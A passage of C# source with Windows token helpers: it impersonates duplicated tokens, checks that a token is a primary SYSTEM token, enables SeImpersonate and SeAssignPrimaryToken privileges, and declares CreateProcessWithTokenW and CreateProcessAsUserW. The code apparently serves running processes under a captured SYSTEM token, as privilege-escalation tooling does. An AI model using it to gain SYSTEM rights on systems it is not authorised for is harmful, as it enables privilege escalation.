        if (string.IsNullOrEmpty(path) || token == IntPtr.Zero || token == new IntPtr(-1)) return false;
        IntPtr impersonation = IntPtr.Zero;
        IntPtr previous = IntPtr.Zero;
        bool impersonating = false;
        bool hasPrevious = false;
        bool result = false;
        try
        {
            if (!PrivNative.DuplicateTokenEx(token, PrivNative.TokenAllAccess, IntPtr.Zero, PrivNative.SecurityImpersonation, PrivNative.TokenImpersonation, out impersonation))
                return false;
            if (!PrivNative.OpenThreadToken(PrivNative.GetCurrentThread(), PrivNative.TokenQuery | PrivNative.TokenImpersonate, true, out previous))
            {
                if (Marshal.GetLastWin32Error() != PrivNative.ErrorNoToken) return false;
                previous = IntPtr.Zero;
            }
            else
            {
                hasPrevious = true;
            }
            if (!PrivNative.SetThreadToken(IntPtr.Zero, impersonation)) return false;
            impersonating = true;
            result = Directory.Exists(path);
        }
        catch
        {
            result = false;
        }
        finally
        {
            if (impersonating)
            {
                bool restored = hasPrevious
                    ? PrivNative.SetThreadToken(IntPtr.Zero, previous)
                    : PrivNative.RevertToSelf();
                if (!restored) result = false;
            }
            if (previous != IntPtr.Zero) PrivNative.CloseHandle(previous);
            if (impersonation != IntPtr.Zero) PrivNative.CloseHandle(impersonation);
        }
        return result;
    }
}

internal static class PrivToken
{
    internal static bool Validate(IntPtr token, out string reason)
    {
        reason = "";
        if (token == IntPtr.Zero || token == new IntPtr(-1))
        {
            reason = "token handle is closed";
            return false;
        }
        int tokenType;
        int tokenTypeError;
        if (!PrivNative.TryGetTokenType(token, out tokenType, out tokenTypeError))
        {
            reason = "token handle cannot be queried: " + tokenTypeError;
            return false;
        }
        if (tokenType != (int)PrivNative.TokenPrimary)
        {
            reason = "token is not a primary token";
            return false;
        }
        string sid = PrivNative.GetTokenUserSID(token);
        if (sid.Length == 0)
        {
            reason = "token identity cannot be queried";
            return false;
        }
        if (!string.Equals(sid, "S-1-5-18", StringComparison.Ordinal))
        {
            reason = "token identity is not SYSTEM: " + sid;
            return false;
        }
        return true;
    }

    internal static bool IsSystemPrimary(IntPtr token, out string sid)
    {
        sid = "";
        if (token == IntPtr.Zero || token == new IntPtr(-1)) return false;
        if (PrivNative.GetTokenType(token) != (int)PrivNative.TokenPrimary) return false;
        sid = PrivNative.GetTokenUserSID(token);
        return string.Equals(sid, "S-1-5-18", StringComparison.Ordinal);
    }

    internal static void EnableProcessPrivileges()
    {
        EnablePrivilege("SeImpersonatePrivilege");
        EnablePrivilege("SeAssignPrimaryTokenPrivilege");
        EnablePrivilege("SeIncreaseQuotaPrivilege");
    }

    private static void EnablePrivilege(string name)
    {
        IntPtr token = IntPtr.Zero;
        try
        {
            if (!PrivNative.OpenProcessToken(PrivNative.GetCurrentProcess(), PrivNative.TokenAdjustPrivileges | PrivNative.TokenQuery, out token)) return;
            PrivNative.Luid luid;
            if (!PrivNative.LookupPrivilegeValue(null, name, out luid)) return;
            PrivNative.TokenPrivileges privileges = new PrivNative.TokenPrivileges();
            privileges.PrivilegeCount = 1;
            privileges.Privilege.Luid = luid;
            privileges.Privilege.Attributes = PrivNative.SePrivilegeEnabled;
            int size = Marshal.SizeOf(typeof(PrivNative.TokenPrivileges));
            IntPtr memory = Marshal.AllocHGlobal(size);
            try
            {
                Marshal.StructureToPtr(privileges, memory, false);
                PrivNative.AdjustTokenPrivileges(token, false, memory, size, IntPtr.Zero, IntPtr.Zero);
            }
            finally
            {
                Marshal.FreeHGlobal(memory);
            }
        }
        catch { }
        finally
        {
            if (token != IntPtr.Zero) PrivNative.CloseHandle(token);
        }
    }
}

internal sealed class PrivNative
{
    internal const uint TokenAssignPrimary = 0x0001;
    internal const uint TokenDuplicate = 0x0002;
    internal const uint TokenQuery = 0x0008;
    internal const uint TokenAdjustPrivileges = 0x0020;
    internal const uint TokenImpersonate = 0x0004;
    internal const uint TokenAllAccess = 983040u | 511u;
    internal const uint SecurityImpersonation = 2;
    internal const uint TokenPrimary = 1;
    internal const uint TokenImpersonation = 2;
    internal const uint SePrivilegeEnabled = 0x00000002;
    internal const int ErrorNoToken = 1008;
    internal const int TokenUserClass = 1;
    internal const int TokenTypeClass = 8;
    internal const uint WaitObject0 = 0;
    internal const uint WaitTimeout = 0x102;
    internal const uint StartUseStdHandles = 0x00000100;
    internal const uint ExtendedStartupInfoPresent = 0x00080000;
    internal const uint CreateNoWindow = 0x08000000;
    internal const uint CreateSuspended = 0x00000004;
    internal const uint HandleFlagInherit = 0x00000001;
    internal const int ProcThreadAttributeHandleList = 0x00020002;
    internal const uint JobObjectLimitKillOnJobClose = 0x00002000;
    internal const int JobObjectExtendedLimitInformationClass = 9;

    [StructLayout(LayoutKind.Sequential)]
    internal struct SecurityAttributes
    {
        public int Length;
        public IntPtr SecurityDescriptor;
        public int InheritHandle;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct StartupInfo
    {
        public int Size;
        public IntPtr Reserved;
        public IntPtr Desktop;
        public IntPtr Title;
        public int X;
        public int Y;
        public int XSize;
        public int YSize;
        public int XCountChars;
        public int YCountChars;
        public int FillAttribute;
        public uint Flags;
        public short ShowWindow;
        public short Reserved2;
        public IntPtr ReservedPointer;
        public IntPtr StdInput;
        public IntPtr StdOutput;
        public IntPtr StdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct StartupInfoEx
    {
        public StartupInfo StartupInfo;
        public IntPtr AttributeList;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct ProcessInformation
    {
        public IntPtr Process;
        public IntPtr Thread;
        public int ProcessId;
        public int ThreadId;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct Luid
    {
        public uint LowPart;
        public int HighPart;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct LuidAndAttributes
    {
        public Luid Luid;
        public uint Attributes;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct TokenPrivileges
    {
        public uint PrivilegeCount;
        public LuidAndAttributes Privilege;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct SidAndAttributes
    {
        public IntPtr Sid;
        public uint Attributes;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct TokenUser
    {
        public SidAndAttributes User;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct JobObjectBasicLimitInformation
    {
        public long PerProcessUserTimeLimit;
        public long PerJobUserTimeLimit;
        public uint LimitFlags;
        public UIntPtr MinimumWorkingSetSize;
        public UIntPtr MaximumWorkingSetSize;
        public uint ActiveProcessLimit;
        public UIntPtr Affinity;
        public uint PriorityClass;
        public uint SchedulingClass;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct IoCounters
    {
        public ulong ReadOperationCount;
        public ulong WriteOperationCount;
        public ulong OtherOperationCount;
        public ulong ReadTransferCount;
        public ulong WriteTransferCount;
        public ulong OtherTransferCount;
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct JobObjectExtendedLimitInformation
    {
        public JobObjectBasicLimitInformation BasicLimitInformation;
        public IoCounters IoInfo;
        public UIntPtr ProcessMemoryLimit;
        public UIntPtr JobMemoryLimit;
        public UIntPtr PeakProcessMemoryUsed;
        public UIntPtr PeakJobMemoryUsed;
    }

    [DllImport("kernel32.dll")]
    internal static extern IntPtr GetCurrentProcess();

    [DllImport("kernel32.dll")]
    internal static extern IntPtr GetCurrentThread();

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool CloseHandle(IntPtr handle);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool SetHandleInformation(IntPtr handle, uint mask, uint flags);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool CreatePipe(out IntPtr readPipe, out IntPtr writePipe, ref SecurityAttributes attributes, uint size);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool InitializeProcThreadAttributeList(IntPtr attributeList, int attributeCount, int flags, ref IntPtr size);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool UpdateProcThreadAttribute(IntPtr attributeList, uint flags, IntPtr attribute, IntPtr value, IntPtr size, IntPtr previousValue, IntPtr returnSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern void DeleteProcThreadAttributeList(IntPtr attributeList);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool ReadFile(IntPtr file, byte[] buffer, int bytesToRead, out int bytesRead, IntPtr overlapped);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern uint WaitForSingleObject(IntPtr handle, uint milliseconds);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool TerminateProcess(IntPtr process, uint exitCode);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool GetExitCodeProcess(IntPtr process, out uint exitCode);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    internal static extern IntPtr CreateJobObject(IntPtr attributes, string name);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool SetInformationJobObject(IntPtr job, int informationClass, ref JobObjectExtendedLimitInformation information, int length);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool AssignProcessToJobObject(IntPtr job, IntPtr process);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool TerminateJobObject(IntPtr job, uint exitCode);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern uint ResumeThread(IntPtr thread);

    [DllImport("advapi32.dll", SetLastError = true)]
    internal static extern bool OpenProcessToken(IntPtr process, uint access, out IntPtr token);

    [DllImport("advapi32.dll", SetLastError = true)]
    internal static extern bool OpenThreadToken(IntPtr thread, uint access, bool openAsSelf, out IntPtr token);

    [DllImport("advapi32.dll", SetLastError = true)]
    internal static extern bool SetThreadToken(IntPtr thread, IntPtr token);

    [DllImport("advapi32.dll", SetLastError = true)]
    internal static extern bool RevertToSelf();

    [DllImport("advapi32.dll", SetLastError = true)]
    internal static extern bool DuplicateTokenEx(IntPtr existingToken, uint access, IntPtr attributes, uint impersonationLevel, uint tokenType, out IntPtr newToken);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    internal static extern bool LookupPrivilegeValue(string system, string name, out Luid luid);

    [DllImport("advapi32.dll", SetLastError = true)]
    internal static extern bool AdjustTokenPrivileges(IntPtr token, bool disableAll, IntPtr newState, int bufferLength, IntPtr previousState, IntPtr returnLength);

    [DllImport("advapi32.dll", SetLastError = true)]
    internal static extern bool GetTokenInformation(IntPtr token, int informationClass, IntPtr information, int length, out int returnLength);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    internal static extern bool ConvertSidToStringSid(IntPtr sid, out IntPtr stringSid);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    internal static extern bool CreateProcessWithTokenW(
        IntPtr token,
        uint logonFlags,
        string applicationName,
        StringBuilder commandLine,
        uint creationFlags,
        IntPtr environment,
        string currentDirectory,
        ref StartupInfoEx startupInfo,
        out ProcessInformation processInformation);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    internal static extern bool CreateProcessAsUserW(
        IntPtr token,
        string applicationName,
        StringBuilder commandLine,
        IntPtr processAttributes,
        IntPtr threadAttributes,
        bool inheritHandles,
        uint creationFlags,
        IntPtr environment,
        string currentDirectory,
        ref StartupInfoEx startupInfo,
        out ProcessInformation processInformation);

    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern IntPtr LocalFree(IntPtr memory);

    internal static int GetTokenType(IntPtr token)
    {
        int needed;
        IntPtr buffer = Marshal.AllocHGlobal(4);
        try
        {
            if (!GetTokenInformation(token, TokenTypeClass, buffer, 4, out needed)) return -1;
            return Marshal.ReadInt32(buffer);
        }
        finally
        {
            Marshal.FreeHGlobal(buffer);
        }
    }

    internal static bool TryGetTokenType(IntPtr token, out int tokenType, out int error)
    {
        tokenType = -1;
        error = 0;
        int needed;
        IntPtr buffer = Marshal.AllocHGlobal(4);
        try
        {
            if (!GetTokenInformation(token, TokenTypeClass, buffer, 4, out needed))
            {
                error = Marshal.GetLastWin32Error();
                return false;
            }
            tokenType = Marshal.ReadInt32(buffer);
            return true;
        }
        finally
        {
            Marshal.FreeHGlobal(buffer);
        }
    }

    internal static string GetTokenUserSID(IntPtr token)
    {
        int needed;
        GetTokenInformation(token, TokenUserClass, IntPtr.Zero, 0, out needed);
        if (needed <= 0) return "";
        IntPtr buffer = Marshal.AllocHGlobal(needed);
        try
        {
            if (!GetTokenInformation(token, TokenUserClass, buffer, needed, out needed)) return "";
            TokenUser user = (TokenUser)Marshal.PtrToStructure(buffer, typeof(TokenUser));
            IntPtr text;
            if (!ConvertSidToStringSid(user.User.Sid, out text)) return "";
            try
            {
                return Marshal.PtrToStringUni(text) ?? "";
            }
            finally
            {
                LocalFree(text);
            }
        }
        finally
        {
            Marshal.FreeHGlobal(buffer);
        }
    }
}

internal static class PrivOutput
{
    internal static void Success(Dictionary<string, object> output)
    {
        output["ok"] = true;
        output["error_code"] = "";
        output["error_message"] = "";
    }

    internal static void Error(Dictionary<string, object> output, string code, string message)
    {
        output["ok"] = false;
        output["error_code"] = code ?? "exec_failed";
        output["error_message"] = message ?? "";
    }
}

internal static class PrivValues
{
    internal static string String(Dictionary<string, object> values, string key, string fallback)
    {
        object value;
        if (values == null || !values.TryGetValue(key, out value) || value == null) return fallback;
        if (value is string) return (string)value;
        if (value is byte[]) return Encoding.UTF8.GetString((byte[])value);
        return Convert.ToString(value, CultureInfo.InvariantCulture);
    }

    internal static byte[] Bytes(Dictionary<string, object> values, string key)
    {
        object value;
        if (values == null || !values.TryGetValue(key, out value) || value == null) return null;
        if (value is byte[]) return (byte[])value;
        if (value is string) return Encoding.UTF8.GetBytes((string)value);
        return null;
    }

    internal static int Int(Dictionary<string, object> values, string key, int fallback)
    {
        object value;
        if (values == null || !values.TryGetValue(key, out value) || value == null) return fallback;
        if (value is byte[]) return ParseInt(Encoding.UTF8.GetString((byte[])value), fallback);
        if (value is string) return ParseInt((string)value, fallback);
        try { return Convert.ToInt32(value, CultureInfo.InvariantCulture); } catch { return fallback; }
    }

    internal static long Long(Dictionary<string, object> values, string key, long fallback)
    {
        object value;
        if (values == null || !values.TryGetValue(key, out value) || value == null) return fallback;
        if (value is byte[]) return ParseLong(Encoding.UTF8.GetString((byte[])value), fallback);
        if (value is string) return ParseLong((string)value, fallback);
        try { return Convert.ToInt64(value, CultureInfo.InvariantCulture); } catch { return fallback; }
    }

    private static int ParseInt(string text, int fallback)
    {
        int parsed;
        return int.TryParse((text ?? "").Trim(), NumberStyles.Integer, CultureInfo.InvariantCulture, out parsed) ? parsed : fallback;
    }

    private static long ParseLong(string text, long fallback)
    {
        long parsed;
        return long.TryParse((text ?? "").Trim(), NumberStyles.Integer, CultureInfo.InvariantCulture, out parsed) ? parsed : fallback;
    }

    internal static bool Bool(Dictionary<string, object> values, string key, bool fallback)
    {
        object value;
        if (values == null || !values.TryGetValue(key, out value) || value == null) return fallback;
        if (value is bool) return (bool)value;
        string text = String(values, key, "").Trim().ToLowerInvariant();
        if (text == "1" || text == "true") return true;
        if (text == "0" || text == "false") return false;
        return fallback;
    }

    internal static string RandomHex(int byteCount)
    {
        byte[] data = new byte[byteCount];
#if NET8_0_OR_GREATER
        RandomNumberGenerator.Fill(data);
#else
        RNGCryptoServiceProvider rng = new RNGCryptoServiceProvider();
        rng.GetBytes(data);
#endif
        StringBuilder builder = new StringBuilder(data.Length * 2);
        for (int i = 0; i < data.Length; i++) builder.Append(data[i].ToString("x2", CultureInfo.InvariantCulture));
        return builder.ToString();
    }

    internal static long NowUnixMS()
    {
        return (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalMilliseconds;
    }
}

internal static class PrivErrors
{
    internal static string Describe(Exception ex)
    {
        if (ex == null) return "unknown error";
        if (ex is TargetInvocationException && ex.InnerException != null) ex = ex.InnerException;
        return ex.GetType().Name + ": " + ex.Message;
    }
}
